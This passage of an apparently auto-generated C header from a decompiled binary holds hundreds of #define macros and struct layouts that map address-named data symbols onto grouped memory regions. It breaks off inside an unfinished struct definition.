#define byte_443be0 data_443a78.byte_443be0
#define byte_443bf0 data_443a78.byte_443bf0
#define byte_443c04 data_443a78.byte_443c04
#define byte_443c14 data_443a78.byte_443c14
#define byte_443c28 data_443a78.byte_443c28
#define byte_443c3c data_443a78.byte_443c3c
#define byte_443c44 data_443a78.byte_443c44
#define byte_443c4c data_443a78.byte_443c4c
#define byte_443c60 data_443a78.byte_443c60
#define byte_443c88 data_443a78.byte_443c88
#define byte_443c9c data_443a78.byte_443c9c
#define byte_443e58 data_443a78.byte_443e58
#define byte_44405a data_443a78.byte_44405a
#define byte_4442e0 data_443a78.byte_4442e0
#define byte_444460 data_443a78.byte_444460
#define dword_444560 data_443a78.dword_444560
#define off_444c80 data_443a78.off_444c80
#define dword_444c84 data_443a78.dword_444c84
#define byte_4453a0 data_443a78.byte_4453a0
#define byte_4453a8 data_443a78.byte_4453a8
#define byte_4453b0 data_443a78.byte_4453b0
#define byte_4453c8 data_443a78.byte_4453c8
#define byte_4453d0 data_443a78.byte_4453d0
#define byte_4453d8 data_443a78.byte_4453d8
#define byte_4453e0 data_443a78.byte_4453e0
#define byte_4453e8 data_443a78.byte_4453e8
#define byte_4453f0 data_443a78.byte_4453f0
#define byte_4453f8 data_443a78.byte_4453f8
#define byte_445400 data_443a78.byte_445400
#define byte_445408 data_443a78.byte_445408
#define byte_445410 data_443a78.byte_445410
#define byte_445418 data_443a78.byte_445418
#define byte_445420 data_443a78.byte_445420
#define byte_445428 data_443a78.byte_445428
#define byte_445430 data_443a78.byte_445430
#define byte_445438 data_443a78.byte_445438
#define byte_445440 data_443a78.byte_445440
#define byte_445448 data_443a78.byte_445448
#define byte_445450 data_443a78.byte_445450
#define byte_445458 data_443a78.byte_445458
#define byte_445460 data_443a78.byte_445460
#define byte_445468 data_443a78.byte_445468
#define byte_445470 data_443a78.byte_445470
#define byte_445478 data_443a78.byte_445478
#define byte_445480 data_443a78.byte_445480
#define byte_445488 data_443a78.byte_445488
#define byte_445490 data_443a78.byte_445490
#define byte_445498 data_443a78.byte_445498
#define byte_4454a0 data_443a78.byte_4454a0
#define byte_4454a8 data_443a78.byte_4454a8
#define byte_4454b0 data_443a78.byte_4454b0
#define byte_4454b8 data_443a78.byte_4454b8
#define byte_4454c0 data_443a78.byte_4454c0
#define byte_4454c8 data_443a78.byte_4454c8
#define byte_4454d0 data_443a78.byte_4454d0
#define byte_4454d8 data_443a78.byte_4454d8
#define byte_4454e0 data_443a78.byte_4454e0
#define byte_4454e8 data_443a78.byte_4454e8
#define byte_4454f0 data_443a78.byte_4454f0
#define byte_4454f8 data_443a78.byte_4454f8
#define byte_445500 data_443a78.byte_445500
#define byte_445508 data_443a78.byte_445508
#define byte_445510 data_443a78.byte_445510
#define byte_445518 data_443a78.byte_445518
#define byte_445520 data_443a78.byte_445520
#define byte_445528 data_443a78.byte_445528
#define byte_445530 data_443a78.byte_445530
#define byte_445538 data_443a78.byte_445538
#define byte_445540 data_443a78.byte_445540
#define byte_445548 data_443a78.byte_445548
#define byte_445550 data_443a78.byte_445550
#define byte_445558 data_443a78.byte_445558
#define byte_445560 data_443a78.byte_445560
#define byte_445568 data_443a78.byte_445568
#define byte_445570 data_443a78.byte_445570
#define byte_445578 data_443a78.byte_445578
#define byte_445580 data_443a78.byte_445580
#define byte_445588 data_443a78.byte_445588
#define byte_445590 data_443a78.byte_445590
#define byte_445598 data_443a78.byte_445598
#define byte_4455a0 data_443a78.byte_4455a0
#define byte_4455a8 data_443a78.byte_4455a8
#define byte_4455b0 data_443a78.byte_4455b0
#define byte_4455e0 data_443a78.byte_4455e0
#define byte_4455ec data_443a78.byte_4455ec
#define byte_4455f8 data_443a78.byte_4455f8
#define byte_445604 data_443a78.byte_445604
#define byte_445610 data_443a78.byte_445610
#define byte_44561c data_443a78.byte_44561c
#define byte_445628 data_443a78.byte_445628
#define byte_445634 data_443a78.byte_445634
#define byte_445640 data_443a78.byte_445640
#define byte_44564c data_443a78.byte_44564c
#define byte_445658 data_443a78.byte_445658
#define byte_445664 data_443a78.byte_445664
#define byte_445670 data_443a78.byte_445670
#define byte_44567c data_443a78.byte_44567c
#define byte_445688 data_443a78.byte_445688
#define byte_445694 data_443a78.byte_445694
#define byte_4456a0 data_443a78.byte_4456a0
#define byte_4456ac data_443a78.byte_4456ac
#define byte_4456b8 data_443a78.byte_4456b8
#define byte_4456c4 data_443a78.byte_4456c4
#define byte_4456d0 data_443a78.byte_4456d0
#define byte_4456dc data_443a78.byte_4456dc
#define byte_4456e8 data_443a78.byte_4456e8
#define byte_4456f4 data_443a78.byte_4456f4
#define byte_445700 data_443a78.byte_445700
#define byte_44570c data_443a78.byte_44570c
#define byte_445718 data_443a78.byte_445718
#define byte_445724 data_443a78.byte_445724
#define byte_445730 data_443a78.byte_445730
#define byte_44573c data_443a78.byte_44573c
#define byte_445748 data_443a78.byte_445748
#define byte_445754 data_443a78.byte_445754
#define byte_445760 data_443a78.byte_445760
#define byte_44576c data_443a78.byte_44576c
#define byte_445784 data_443a78.byte_445784
#define byte_445790 data_443a78.byte_445790
#define byte_44579c data_443a78.byte_44579c
#define byte_4457a8 data_443a78.byte_4457a8
#define byte_4457b4 data_443a78.byte_4457b4
#define byte_4457c0 data_443a78.byte_4457c0
#define byte_4457cc data_443a78.byte_4457cc
#define byte_4457d8 data_443a78.byte_4457d8
#define byte_4457e4 data_443a78.byte_4457e4
#define byte_4457f0 data_443a78.byte_4457f0
#define byte_4457fc data_443a78.byte_4457fc
#define byte_445808 data_443a78.byte_445808
#define byte_445814 data_443a78.byte_445814
#define byte_445820 data_443a78.byte_445820
#define byte_44582c data_443a78.byte_44582c
#define byte_445838 data_443a78.byte_445838
#define byte_445850 data_443a78.byte_445850
#define byte_44585c data_443a78.byte_44585c
#define byte_445868 data_443a78.byte_445868
#define byte_445874 data_443a78.byte_445874
#define byte_445880 data_443a78.byte_445880
#define byte_44588c data_443a78.byte_44588c
#define byte_445898 data_443a78.byte_445898
#define byte_4458a4 data_443a78.byte_4458a4
#define byte_4458b0 data_443a78.byte_4458b0
#define byte_4458bc data_443a78.byte_4458bc
#define byte_4458c8 data_443a78.byte_4458c8
#define byte_4458d4 data_443a78.byte_4458d4
#define byte_4458e0 data_443a78.byte_4458e0
#define byte_4458ec data_443a78.byte_4458ec
#define byte_4458fc data_443a78.byte_4458fc
#define byte_44590c data_443a78.byte_44590c
#define byte_44591c data_443a78.byte_44591c
#define byte_44592c data_443a78.byte_44592c
#define byte_445938 data_443a78.byte_445938
#define byte_445944 data_443a78.byte_445944
#define byte_445950 data_443a78.byte_445950
#define byte_44595c data_443a78.byte_44595c
#define byte_445968 data_443a78.byte_445968
#define byte_445974 data_443a78.byte_445974
#define byte_445980 data_443a78.byte_445980
#define byte_44598c data_443a78.byte_44598c
#define byte_445998 data_443a78.byte_445998
#define byte_4459a4 data_443a78.byte_4459a4
#define byte_4459b0 data_443a78.byte_4459b0
#define byte_4459c8 data_443a78.byte_4459c8
#define byte_4459d4 data_443a78.byte_4459d4
#define byte_4459ec data_443a78.byte_4459ec
#define byte_4459f8 data_443a78.byte_4459f8
#define byte_445a04 data_443a78.byte_445a04
#define byte_445a1c data_443a78.byte_445a1c
#define byte_445a2c data_443a78.byte_445a2c
#define byte_445a38 data_443a78.byte_445a38
#define byte_445a44 data_443a78.byte_445a44
#define byte_445a50 data_443a78.byte_445a50
#define byte_445a5c data_443a78.byte_445a5c
#define byte_445a68 data_443a78.byte_445a68
#define byte_445a74 data_443a78.byte_445a74
#define byte_445a8c data_443a78.byte_445a8c
#define byte_445a98 data_443a78.byte_445a98
#define byte_445aa8 data_443a78.byte_445aa8
#define byte_445ab4 data_443a78.byte_445ab4
#define byte_445ac0 data_443a78.byte_445ac0
#define byte_445acc data_443a78.byte_445acc
#define byte_445ad8 data_443a78.byte_445ad8
#define byte_445ae4 data_443a78.byte_445ae4
#define byte_445af0 data_443a78.byte_445af0
#define byte_445afc data_443a78.byte_445afc
#define byte_445b0c data_443a78.byte_445b0c
#define byte_445b18 data_443a78.byte_445b18
#define byte_445b24 data_443a78.byte_445b24
#define byte_445b30 data_443a78.byte_445b30
#define byte_445b3c data_443a78.byte_445b3c
#define byte_445b48 data_443a78.byte_445b48
#define byte_445b54 data_443a78.byte_445b54
#define byte_445b6c data_443a78.byte_445b6c
#define byte_445b7c data_443a78.byte_445b7c
#define byte_445b88 data_443a78.byte_445b88
#define byte_445b94 data_443a78.byte_445b94
#define byte_445ba0 data_443a78.byte_445ba0
#define byte_445bac data_443a78.byte_445bac
#define byte_445bc4 data_443a78.byte_445bc4
#define byte_445bd4 data_443a78.byte_445bd4
#define byte_445be0 data_443a78.byte_445be0
#define byte_445bec data_443a78.byte_445bec
#define byte_445bf8 data_443a78.byte_445bf8
#define byte_445c10 data_443a78.byte_445c10
#define byte_445c20 data_443a78.byte_445c20
#define byte_445c2c data_443a78.byte_445c2c
#define byte_445c38 data_443a78.byte_445c38
#define byte_445c44 data_443a78.byte_445c44
#define byte_445c54 data_443a78.byte_445c54
#define byte_445c60 data_443a78.byte_445c60
#define byte_445c6c data_443a78.byte_445c6c
#define byte_445c78 data_443a78.byte_445c78
#define byte_445c88 data_443a78.byte_445c88
#define byte_445c94 data_443a78.byte_445c94
#define byte_445ca0 data_443a78.byte_445ca0
#define byte_445cac data_443a78.byte_445cac
#define byte_445cb8 data_443a78.byte_445cb8
#define byte_445cc4 data_443a78.byte_445cc4
#define byte_445cd0 data_443a78.byte_445cd0
#define byte_445cdc data_443a78.byte_445cdc
#define byte_445ce8 data_443a78.byte_445ce8
#define byte_445cf4 data_443a78.byte_445cf4
#define byte_445d00 data_443a78.byte_445d00
#define byte_445d0c data_443a78.byte_445d0c
#define byte_445d18 data_443a78.byte_445d18
#define byte_445d24 data_443a78.byte_445d24
#define byte_445d30 data_443a78.byte_445d30
#define byte_445d3c data_443a78.byte_445d3c
#define byte_445d48 data_443a78.byte_445d48
#define byte_445d54 data_443a78.byte_445d54
#define byte_445d60 data_443a78.byte_445d60
#define byte_445d6c data_443a78.byte_445d6c
#define byte_445d78 data_443a78.byte_445d78
#define byte_445d84 data_443a78.byte_445d84
#define byte_445d90 data_443a78.byte_445d90
#define byte_445da0 data_443a78.byte_445da0
#define byte_445da8 data_443a78.byte_445da8
#define byte_445db4 data_443a78.byte_445db4
#define byte_445dc0 data_443a78.byte_445dc0
#define byte_445dcc data_443a78.byte_445dcc
#define byte_445dd8 data_443a78.byte_445dd8
#define byte_445de4 data_443a78.byte_445de4
#define byte_445df0 data_443a78.byte_445df0
#define byte_445dfc data_443a78.byte_445dfc
#define byte_445e08 data_443a78.byte_445e08
#define byte_445e14 data_443a78.byte_445e14
#define byte_445e20 data_443a78.byte_445e20
#define byte_445e2c data_443a78.byte_445e2c
#define byte_445e38 data_443a78.byte_445e38
#define byte_445e44 data_443a78.byte_445e44
#define byte_445e50 data_443a78.byte_445e50
#define byte_445e5c data_443a78.byte_445e5c
#define byte_445e68 data_443a78.byte_445e68
#define byte_445e74 data_443a78.byte_445e74
#define byte_445e8c data_443a78.byte_445e8c
#define byte_445ea4 data_443a78.byte_445ea4
#define byte_445eb0 data_443a78.byte_445eb0
#define byte_445ebc data_443a78.byte_445ebc
#define byte_445ec8 data_443a78.byte_445ec8
#define byte_445ee0 data_443a78.byte_445ee0
#define byte_445eec data_443a78.byte_445eec
#define byte_445ef8 data_443a78.byte_445ef8
#define byte_445f04 data_443a78.byte_445f04
#define byte_445f10 data_443a78.byte_445f10
#define byte_445f1c data_443a78.byte_445f1c
#define byte_445f28 data_443a78.byte_445f28
#define byte_445f34 data_443a78.byte_445f34
#define byte_445f40 data_443a78.byte_445f40
#define byte_445f4c data_443a78.byte_445f4c
#define byte_445f5c data_443a78.byte_445f5c
#define byte_445f68 data_443a78.byte_445f68
#define byte_445f74 data_443a78.byte_445f74
#define byte_445f80 data_443a78.byte_445f80
#define byte_445f8c data_443a78.byte_445f8c
#define byte_445f98 data_443a78.byte_445f98
#define byte_445fa4 data_443a78.byte_445fa4
#define byte_445fb0 data_443a78.byte_445fb0
#define byte_445fbc data_443a78.byte_445fbc
#define byte_445fc8 data_443a78.byte_445fc8
#define byte_445fd4 data_443a78.byte_445fd4
#define byte_445fe0 data_443a78.byte_445fe0
#define byte_445fec data_443a78.byte_445fec
#define byte_445ff8 data_443a78.byte_445ff8
#define byte_446004 data_443a78.byte_446004
#define byte_446010 data_443a78.byte_446010
#define byte_44601c data_443a78.byte_44601c
#define byte_446028 data_443a78.byte_446028
#define byte_446034 data_443a78.byte_446034
#define byte_446040 data_443a78.byte_446040
#define byte_44604c data_443a78.byte_44604c
#define byte_446058 data_443a78.byte_446058
#define byte_446064 data_443a78.byte_446064
#define byte_446070 data_443a78.byte_446070
#define byte_44607c data_443a78.byte_44607c
#define byte_446088 data_443a78.byte_446088
#define byte_446094 data_443a78.byte_446094
#define byte_4460a0 data_443a78.byte_4460a0
#define byte_4460ac data_443a78.byte_4460ac
#define byte_4460b8 data_443a78.byte_4460b8
#define byte_4460c4 data_443a78.byte_4460c4
#define byte_4460d0 data_443a78.byte_4460d0
#define byte_4460dc data_443a78.byte_4460dc
#define byte_4460e8 data_443a78.byte_4460e8
#define byte_4460f4 data_443a78.byte_4460f4
#define byte_446100 data_443a78.byte_446100
#define byte_44610c data_443a78.byte_44610c
#define byte_446118 data_443a78.byte_446118
#define byte_446124 data_443a78.byte_446124
#define byte_446130 data_443a78.byte_446130
#define byte_44613c data_443a78.byte_44613c
#define byte_446148 data_443a78.byte_446148
#define byte_446154 data_443a78.byte_446154
#define byte_446160 data_443a78.byte_446160
#define byte_44616c data_443a78.byte_44616c
#define byte_446178 data_443a78.byte_446178
#define byte_446184 data_443a78.byte_446184
#define byte_446190 data_443a78.byte_446190
#define byte_44619c data_443a78.byte_44619c
#define byte_4461a8 data_443a78.byte_4461a8
#define byte_4461b4 data_443a78.byte_4461b4
#define byte_4461c0 data_443a78.byte_4461c0
#define byte_4461cc data_443a78.byte_4461cc
#define byte_4461d8 data_443a78.byte_4461d8
#define byte_4461e4 data_443a78.byte_4461e4
#define byte_4461f0 data_443a78.byte_4461f0
#define byte_4461fc data_443a78.byte_4461fc
#define byte_446208 data_443a78.byte_446208
#define byte_446214 data_443a78.byte_446214
#define byte_446220 data_443a78.byte_446220
#define byte_44622c data_443a78.byte_44622c
#define byte_44623c data_443a78.byte_44623c
#define byte_446248 data_443a78.byte_446248
#define byte_446254 data_443a78.byte_446254
#define byte_446260 data_443a78.byte_446260
#define byte_44626c data_443a78.byte_44626c
#define byte_446278 data_443a78.byte_446278
#define byte_446284 data_443a78.byte_446284
#define byte_446290 data_443a78.byte_446290
#define byte_44629c data_443a78.byte_44629c
#define byte_4462a8 data_443a78.byte_4462a8
#define byte_4462b4 data_443a78.byte_4462b4
#define byte_4462c0 data_443a78.byte_4462c0
#define byte_4462cc data_443a78.byte_4462cc
#define byte_4462d8 data_443a78.byte_4462d8
#define byte_4462e4 data_443a78.byte_4462e4
#define byte_4462f0 data_443a78.byte_4462f0
#define byte_4462fc data_443a78.byte_4462fc
#define byte_446308 data_443a78.byte_446308
#define byte_446314 data_443a78.byte_446314
#define byte_446320 data_443a78.byte_446320
#define byte_44632c data_443a78.byte_44632c
#define byte_446338 data_443a78.byte_446338
#define byte_446348 data_443a78.byte_446348
#define byte_446358 data_443a78.byte_446358
#define byte_446368 data_443a78.byte_446368
#define byte_446374 data_443a78.byte_446374
#define byte_446380 data_443a78.byte_446380
#define byte_44638c data_443a78.byte_44638c
#define byte_446398 data_443a78.byte_446398
#define byte_4463a4 data_443a78.byte_4463a4
#define byte_4463b0 data_443a78.byte_4463b0
#define byte_4463bc data_443a78.byte_4463bc
#define byte_4463c8 data_443a78.byte_4463c8
#define byte_4463d8 data_443a78.byte_4463d8
#define byte_4463e8 data_443a78.byte_4463e8
#define byte_4463f8 data_443a78.byte_4463f8
#define byte_446408 data_443a78.byte_446408
#define byte_446418 data_443a78.byte_446418
#define byte_446428 data_443a78.byte_446428
#define byte_446434 data_443a78.byte_446434
#define byte_44644c data_443a78.byte_44644c
#define byte_446464 data_443a78.byte_446464
#define byte_44647c data_443a78.byte_44647c
#define byte_446494 data_443a78.byte_446494
#define byte_4464a0 data_443a78.byte_4464a0
#define byte_4464ac data_443a78.byte_4464ac
#define byte_4464b8 data_443a78.byte_4464b8
#define byte_4464c8 data_443a78.byte_4464c8
#define byte_4464d4 data_443a78.byte_4464d4
#define byte_4464e0 data_443a78.byte_4464e0
#define byte_4464ec data_443a78.byte_4464ec
#define byte_4464f8 data_443a78.byte_4464f8
#define byte_446504 data_443a78.byte_446504
#define byte_446510 data_443a78.byte_446510
#define byte_44651c data_443a78.byte_44651c
#define byte_446528 data_443a78.byte_446528
#define byte_446540 data_443a78.byte_446540
#define byte_446558 data_443a78.byte_446558
#define byte_446564 data_443a78.byte_446564
#define byte_446570 data_443a78.byte_446570
#define byte_446580 data_443a78.byte_446580
#define byte_446590 data_443a78.byte_446590
#define byte_44659c data_443a78.byte_44659c
#define byte_4465a8 data_443a78.byte_4465a8
#define byte_4465b4 data_443a78.byte_4465b4
#define byte_4465c0 data_443a78.byte_4465c0
#define byte_4465cc data_443a78.byte_4465cc
#define byte_4465d8 data_443a78.byte_4465d8
#define byte_446630 data_443a78.byte_446630
#define byte_446640 data_443a78.byte_446640
#define byte_446658 data_443a78.byte_446658
#define byte_44666c data_443a78.byte_44666c
#define byte_446684 data_443a78.byte_446684
#define byte_44669c data_443a78.byte_44669c
#define byte_446ac0 data_443a78.byte_446ac0
#define byte_446ad8 data_443a78.byte_446ad8
#define byte_446ae8 data_443a78.byte_446ae8
#define byte_446afc data_443a78.byte_446afc
#define byte_446b04 data_443a78.byte_446b04
#define byte_446b0c data_443a78.byte_446b0c
#define byte_446b1c data_443a78.byte_446b1c
#define byte_446b40 data_443a78.byte_446b40
#define byte_446b68 data_443a78.byte_446b68
#define byte_446b8c data_443a78.byte_446b8c
#define byte_446bb4 data_443a78.byte_446bb4
#define byte_446bd0 data_443a78.byte_446bd0
#define byte_446bf4 data_443a78.byte_446bf4
#define byte_446c0c data_443a78.byte_446c0c
#define byte_446c2c data_443a78.byte_446c2c
#define byte_446c44 data_443a78.byte_446c44
#define byte_446c68 data_443a78.byte_446c68
#define byte_446c80 data_443a78.byte_446c80
#define byte_446ca0 data_443a78.byte_446ca0
#define byte_446cb8 data_443a78.byte_446cb8
#define byte_446ce4 data_443a78.byte_446ce4
#define byte_446d18 data_443a78.byte_446d18
#define byte_446d30 data_443a78.byte_446d30
#define byte_446d48 data_443a78.byte_446d48
#define byte_446d60 data_443a78.byte_446d60
#define byte_446d80 data_443a78.byte_446d80
#define byte_446da0 data_443a78.byte_446da0
#define byte_446dc4 data_443a78.byte_446dc4
#define byte_446de0 data_443a78.byte_446de0
#define byte_446e00 data_443a78.byte_446e00
#define byte_446e28 data_443a78.byte_446e28
#define byte_446e4c data_443a78.byte_446e4c
#define byte_446e68 data_443a78.byte_446e68
#define byte_446e84 data_443a78.byte_446e84
#define byte_446ea0 data_443a78.byte_446ea0
#define byte_446eb4 data_443a78.byte_446eb4
#define byte_446ed8 data_443a78.byte_446ed8
#define byte_446efc data_443a78.byte_446efc
#define byte_446f28 data_443a78.byte_446f28
#define byte_446f4c data_443a78.byte_446f4c
#define byte_446f6c data_443a78.byte_446f6c
#define byte_446f88 data_443a78.byte_446f88
#define byte_446fac data_443a78.byte_446fac
#define byte_446fd4 data_443a78.byte_446fd4
#define byte_44700c data_443a78.byte_44700c
#define byte_44702c data_443a78.byte_44702c
#define byte_447054 data_443a78.byte_447054
#define byte_447078 data_443a78.byte_447078
#define byte_44709c data_443a78.byte_44709c
#define byte_4470bc data_443a78.byte_4470bc
#define byte_4470dc data_443a78.byte_4470dc
#define byte_447100 data_443a78.byte_447100
#define byte_447120 data_443a78.byte_447120
#define byte_447144 data_443a78.byte_447144
#define byte_447160 data_443a78.byte_447160
#define byte_447188 data_443a78.byte_447188
#define byte_4471a8 data_443a78.byte_4471a8
#define byte_4471cc data_443a78.byte_4471cc
#define byte_4471ec data_443a78.byte_4471ec
#define byte_4471f8 data_443a78.byte_4471f8
#define byte_447200 data_443a78.byte_447200
#define byte_447380 data_443a78.byte_447380
#define byte_447390 data_443a78.byte_447390
#define byte_4473a4 data_443a78.byte_4473a4
#define byte_4473bc data_443a78.byte_4473bc
#define byte_4473c4 data_443a78.byte_4473c4
#define byte_4473d8 data_443a78.byte_4473d8
#define byte_4473ec data_443a78.byte_4473ec
#define byte_447404 data_443a78.byte_447404
#define byte_447414 data_443a78.byte_447414
#define byte_447430 data_443a78.byte_447430
#define byte_447448 data_443a78.byte_447448
#define byte_447464 data_443a78.byte_447464
#define byte_44747c data_443a78.byte_44747c
#define byte_4474a0 data_443a78.byte_4474a0
#define byte_4474c0 data_443a78.byte_4474c0
#define off_448660 data_443a78.off_448660
#define off_44867c data_443a78.off_44867c
#define byte_4486bc data_443a78.byte_4486bc
#define off_4486e0 data_443a78.off_4486e0
struct data_448918 { // next to each other, as in the program
  unsigned __int8 byte_448918[8]; // its end is not proven
  unsigned __int8 unnamed_448920[4];
  unsigned __int8 byte_448924[12]; // its end is not proven
};
extern struct data_448918 data_448918;
#define byte_448918 data_448918.byte_448918
#define byte_448924 data_448918.byte_448924
struct data_448944 { // next to each other, as in the program
  unsigned __int8 byte_448944[12]; // its end is not proven
  unsigned __int8 byte_448950[4];
  unsigned __int8 byte_448954[4];
  unsigned __int8 byte_448958[8]; // its end is not proven
  unsigned __int8 byte_448960[4];
  unsigned __int8 byte_448964[4];
  unsigned __int8 byte_448968[8]; // its end is not proven
  unsigned __int8 byte_448970[8];
  unsigned __int8 byte_448978[8]; // its end is not proven
  unsigned __int8 byte_448980[4];
  unsigned __int8 byte_448984[4];
  unsigned __int8 byte_448988[8]; // its end is not proven
};
extern struct data_448944 data_448944;
#define byte_448944 data_448944.byte_448944
#define byte_448950 data_448944.byte_448950
#define byte_448954 data_448944.byte_448954
#define byte_448958 data_448944.byte_448958
#define byte_448960 data_448944.byte_448960
#define byte_448964 data_448944.byte_448964
#define byte_448968 data_448944.byte_448968
#define byte_448970 data_448944.byte_448970
#define byte_448978 data_448944.byte_448978
#define byte_448980 data_448944.byte_448980
#define byte_448984 data_448944.byte_448984
#define byte_448988 data_448944.byte_448988
struct data_44a9ac { // next to each other, as in the program
  void *off_44a9ac[1]; // its end is not proven
  unsigned __int8 more_44a9b0[20];
  void *more_44a9c4[1];
  unsigned __int8 more_44a9c8[12];
  void *more_44a9d4[2];
  unsigned __int8 more_44a9dc[4];
  unsigned __int8 byte_44a9e0[12]; // its end is not proven
  void *more_44a9ec[2];
  unsigned __int8 more_44a9f4[12];
  void *more_44aa00[3];
  unsigned __int8 more_44aa0c[4];
  void *off_44aa10[1];
  unsigned __int8 more_44aa14[20];
  void *more_44aa28[1];
  unsigned __int8 byte_44aa2c[12]; // its end is not proven
  void *more_44aa38[2];
  unsigned __int8 byte_44aa40[12]; // its end is not proven
  void *more_44aa4c[2];
  unsigned __int8 more_44aa54[12];
  void *more_44aa60[3];
  unsigned __int8 more_44aa6c[4];
  void *off_44aa70[1];
  unsigned __int8 more_44aa74[20];
  void *more_44aa88[1];
  unsigned __int8 byte_44aa8c[12]; // its end is not proven
  void *more_44aa98[2];
  unsigned __int8 byte_44aaa0[12]; // its end is not proven
  void *more_44aaac[1];
  void *off_44aab0[2];
  unsigned __int8 more_44aab8[4];
  void *off_44aabc[1];
  unsigned __int8 more_44aac0[20];
  void *more_44aad4[1];
  unsigned __int8 byte_44aad8[12];
  void *more_44aae4[2];
  unsigned __int8 more_44aaec[12];
  void *more_44aaf8[4];
  unsigned __int8 more_44ab08[4];
  void *more_44ab0c[1];
  unsigned __int8 more_44ab10[20];
  void *more_44ab24[1];
  unsigned __int8 byte_44ab28[12]; // its end is not proven
  void *more_44ab34[2];
  unsigned __int8 more_44ab3c[12];
  void *more_44ab48[2];
  unsigned __int8 more_44ab50[4];
  void *more_44ab54[1];
  unsigned __int8 more_44ab58[20];
  void *more_44ab6c[1];
};
extern struct data_44a9ac data_44a9ac;
#define off_44a9ac data_44a9ac.off_44a9ac
#define byte_44a9e0 data_44a9ac.byte_44a9e0
#define off_44aa10 data_44a9ac.off_44aa10
#define byte_44aa2c data_44a9ac.byte_44aa2c
#define byte_44aa40 data_44a9ac.byte_44aa40
#define off_44aa70 data_44a9ac.off_44aa70
#define byte_44aa8c data_44a9ac.byte_44aa8c
#define byte_44aaa0 data_44a9ac.byte_44aaa0
#define off_44aab0 data_44a9ac.off_44aab0
#define off_44aabc data_44a9ac.off_44aabc
#define byte_44aad8 data_44a9ac.byte_44aad8
#define byte_44ab28 data_44a9ac.byte_44ab28
struct data_44b004 { // next to each other, as in the program
  unsigned __int8 byte_44b004[1056];
  void *more_44b424[2];
  unsigned __int8 more_44b42c[28];
  void *more_44b448[1];
  unsigned __int8 more_44b44c[28];
  void *more_44b468[1];
  unsigned __int8 more_44b46c[8];
  void *more_44b474[1];
  unsigned __int8 more_44b478[24];
  void *more_44b490[1];
  unsigned __int8 more_44b494[8];
  void *more_44b49c[1];
  unsigned __int8 more_44b4a0[24];
  void *more_44b4b8[1];
  unsigned __int8 more_44b4bc[28];
  void *more_44b4d8[1];
  unsigned __int8 more_44b4dc[28];
  void *more_44b4f8[1];
  unsigned __int8 more_44b4fc[28];
  void *more_44b518[1];
  unsigned __int8 more_44b51c[28];
  void *more_44b538[1];
  unsigned __int8 more_44b53c[28];
  void *more_44b558[1];
  unsigned __int8 more_44b55c[28];
  void *more_44b578[1];
  unsigned __int8 more_44b57c[28];
  void *more_44b598[1];
  unsigned __int8 more_44b59c[24];
  void *more_44b5b4[2];
  unsigned __int8 more_44b5bc[28];
  void *more_44b5d8[1];
  unsigned __int8 more_44b5dc[24];
  void *more_44b5f4[2];
  unsigned __int8 more_44b5fc[24];
  void *more_44b614[2];
  unsigned __int8 more_44b61c[28];
  void *more_44b638[1];
  unsigned __int8 more_44b63c[28];
  void *more_44b658[1];
  unsigned __int8 more_44b65c[28];
  void *more_44b678[1];
  unsigned __int8 more_44b67c[28];
  void *more_44b698[1];
  unsigned __int8 more_44b69c[28];
  void *more_44b6b8[1];
  unsigned __int8 more_44b6bc[28];
  void *more_44b6d8[1];
  unsigned __int8 more_44b6dc[8];
  void *more_44b6e4[1];
  unsigned __int8 more_44b6e8[24];
  void *more_44b700[1];
  unsigned __int8 more_44b704[8];
  void *more_44b70c[1];
  unsigned __int8 more_44b710[24];
  void *more_44b728[1];
  unsigned __int8 more_44b72c[28];
  void *more_44b748[1];
  unsigned __int8 more_44b74c[28];
  void *more_44b768[1];
  unsigned __int8 more_44b76c[28];
  void *more_44b788[1];
  unsigned __int8 more_44b78c[28];
  void *more_44b7a8[1];
  unsigned __int8 more_44b7ac[28];
  void *more_44b7c8[1];
  unsigned __int8 more_44b7cc[28];
  void *more_44b7e8[1];
  unsigned __int8 more_44b7ec[8];
  void *more_44b7f4[1];
  unsigned __int8 more_44b7f8[24];
  void *more_44b810[1];
  unsigned __int8 more_44b814[8];
  void *more_44b81c[1];
  unsigned __int8 more_44b820[24];
  void *more_44b838[1];
  unsigned __int8 more_44b83c[8];
  void *more_44b844[1];
  unsigned __int8 more_44b848[8];
  void *more_44b850[1];
  unsigned __int8 more_44b854[28];
  void *more_44b870[1];
  unsigned __int8 more_44b874[28];
  void *more_44b890[1];
  unsigned __int8 more_44b894[24];
  void *more_44b8ac[2];
  unsigned __int8 more_44b8b4[24];
  void *more_44b8cc[2];
  unsigned __int8 byte_44b8d4[4]; // its end is not proven
  void *more_44b8d8[1];
  unsigned __int8 more_44b8dc[4];
  void *more_44b8e0[1];
  unsigned __int8 more_44b8e4[4];
  void *more_44b8e8[2];
  unsigned __int8 byte_44b8f0[4];
  void *more_44b8f4[1];
  unsigned __int8 more_44b8f8[16];
  void *more_44b908[1];
  unsigned __int8 byte_44b90c[4]; // its end is not proven
  void *more_44b910[1];
  unsigned __int8 more_44b914[16];
  void *more_44b924[1];
  unsigned __int8 more_44b928[24];
  void *more_44b940[1];
  unsigned __int8 more_44b944[28];
  void *more_44b960[1];
  unsigned __int8 more_44b964[28];
  void *more_44b980[1];
  unsigned __int8 more_44b984[28];
  void *more_44b9a0[1];
  unsigned __int8 more_44b9a4[28];
  void *more_44b9c0[1];
  unsigned __int8 more_44b9c4[28];
  void *more_44b9e0[1];
  unsigned __int8 more_44b9e4[28];
  void *more_44ba00[1];
  unsigned __int8 more_44ba04[1020];
};
extern struct data_44b004 data_44b004;
#define byte_44b004 data_44b004.byte_44b004
#define byte_44b8d4 data_44b004.byte_44b8d4
#define byte_44b8f0 data_44b004.byte_44b8f0
#define byte_44b90c data_44b004.byte_44b90c
#define unk_44b104 (*(_BYTE *)((char *)&data_44b004 + 256))
struct data_45a1b8 { // next to each other, as in the program
  unsigned __int8 byte_45a1b8[88]; // its end is not proven
  int dword_45a210;
  int dword_45a214;
  unsigned __int8 unnamed_45a218[8];
  int dword_45a220[89];
  unsigned __int8 unnamed_45a384[4];
  unsigned __int8 byte_45a388[4];
  unsigned __int8 byte_45a38c[4];
  void *more_45a390[2];
  int dword_45a398;
  int dword_45a39c;
  unsigned __int8 byte_45a3a0[64]; // its end is not proven
  int dword_45a3e0;
  unsigned __int8 unnamed_45a3e4[12];
  int dword_45a3f0[72]; // its end is not proven
  void *off_45a510[1]; // its end is not proven
  unsigned __int8 more_45a514[4];
  void *more_45a518[1];
  unsigned __int8 more_45a51c[628];
  unsigned __int8 byte_45a790[257];
  unsigned __int8 unnamed_45a891[7];
  unsigned __int8 byte_45a898[256];
  unsigned __int8 byte_45a998[544];
